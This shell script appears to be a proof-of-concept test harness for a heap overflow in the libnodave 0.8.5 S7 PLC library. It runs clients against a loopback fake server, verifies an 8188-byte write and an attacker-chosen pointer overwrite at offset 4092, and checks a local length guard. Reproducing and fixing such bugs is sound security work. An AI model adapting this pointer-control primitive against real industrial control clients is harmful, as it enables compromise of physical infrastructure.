#!/bin/sh
# Real libnodave 0.8.5 call path under GCC ASan against a loopback-only fake
# S7 endpoint. No library source is modified except a guarded copy built from
# ../../src/local-fix.patch (locally written, not an upstream fix).
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
TARBALL="$HERE/../src/libnodave-0.8.5.tar.gz"
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT
tar xzf "$TARBALL" -C "$TMP"
SRC="$TMP/libnodave-0.8.5"
mkdir -p "$SRC/guard"
cp "$SRC/nodave.c" "$SRC/guard/nodave.c"
# Insert the exact local guard from ../../src/local-fix.patch.
LINE=$(grep -n 'length=b\[3\]+0x100\*b\[2\];' "$SRC/guard/nodave.c" | cut -d: -f1)
python3 - "$SRC/guard/nodave.c" "$LINE" <<'PY'
import sys
p, n = sys.argv[1], int(sys.argv[2])
lines = open(p).readlines()
lines.insert(n, '\tif (length<4 || length>daveMaxRawLen) return 0; /* local guard, not upstream */\n')
open(p, 'w').writelines(lines)
PY

CC="gcc -g -O0 -I. -DLINUX -DDAVE_LITTLE_ENDIAN -fsanitize=address -fsanitize-recover=address"
(cd "$SRC" && $CC nodave.c openSocket.c "$HERE/real_client.c" -o real_client_asan 2>/dev/null) || exit 1
(cd "$SRC" && $CC guard/nodave.c openSocket.c "$HERE/real_client.c" -o real_client_guard 2>/dev/null) || exit 1
(cd "$SRC" && gcc -g -O0 -no-pie -fno-pie -I. -DLINUX -DDAVE_LITTLE_ENDIAN \
    -fsanitize=address -fsanitize-recover=address nodave.c openSocket.c \
    "$HERE/ptr_client.c" -o ptr_client_asan 2>/dev/null) || exit 1
MARKER=$(nm -n "$SRC/ptr_client_asan" | grep ' marker_bytes$' | cut -d' ' -f1)
OVERRIDE=$(python3 -c 'import sys; print(int(sys.argv[1],16).to_bytes(8,"little").hex())' "$MARKER")

run_case() {
    name=$1; port=$2; length=$3; binary=$4; override=$5
    (cd "$HERE" && python3 fake_s7.py "$port" position "$length" "$override") > "$TMP/$name.server" 2>&1 &
    srv=$!
    sleep 0.4
    ASAN_OPTIONS=halt_on_error=0:abort_on_error=0:detect_leaks=0 \
        "$binary" "$port" "$length" > "$TMP/$name.client" 2>&1
    wait $srv
}

run_case attack 18501 0x2000 "$SRC/real_client_asan" ""
run_case safe   18502 0x40    "$SRC/real_client_asan" ""
run_case guard  18503 0x2000 "$SRC/real_client_guard" ""
run_case ptr    18504 0x2000 "$SRC/ptr_client_asan" "4092:$OVERRIDE"
MARKER_SHORT=$(python3 -c 'import sys; print(hex(int(sys.argv[1],16)))' "$MARKER")

pass=0; fail=0
check() {
    if grep -aq "$2" "$1"; then pass=$((pass+1)); else
        echo "FAIL: $3"; fail=$((fail+1));
    fi
}
check_absent() {
    if grep -aq "$2" "$1"; then echo "FAIL: $3"; fail=$((fail+1));
    else pass=$((pass+1)); fi
}
A="$TMP/attack.client"; S="$TMP/safe.client"
G="$TMP/guard.client"; P="$TMP/ptr.client"
check "$A" 'WRITE of size 8188' 'attack: ASan WRITE report'
check "$A" '_daveTimedRecv .*nodave.c:3583' 'attack: real sink frame'
check "$A" '_daveReadISOPacket .*nodave.c:3679' 'attack: pinned function frame'
check "$A" '_daveConnectPLCTCP .*nodave.c:3889' 'attack: live connection frame'
check "$A" '4248-byte region' 'attack: daveConnection allocation'
check "$A" 'CLIENT_SWEEP IN_OBJECT first_off=2048 last_off=4199 wrong=0' 'attack: in-object chosen bytes'
check "$A" 'CLIENT_FIELDS resultPointer=(nil) _resultPointer=0x403020100fffefd' 'attack: live pointer overwritten'
check "$S" 'CLIENT_FIELDS resultPointer=(nil) _resultPointer=(nil)' 'safe: fields unchanged'
check_absent "$S" 'ERROR: AddressSanitizer' 'safe: ASan clean'
check "$G" 'CLIENT_FIELDS resultPointer=(nil) _resultPointer=(nil)' 'guard: fields unchanged'
check_absent "$G" 'WRITE of size 8188' 'guard: no overflow WRITE'
check "$P" "CLIENT_FIELDS resultPointer=(nil) _resultPointer=$MARKER_SHORT" 'ptr: chosen pointer in live field'
check "$P" 'CLIENT_DEREF_U16=23205 CLIENT_DEREF_U8=90' 'ptr: library dereferenced chosen pointer'
echo "REALPATH_OK $pass PASS / $fail FAIL"
echo "MARKER_ADDR=$MARKER_SHORT OVERRIDE=4092:$OVERRIDE"
[ "$fail" -eq 0 ]
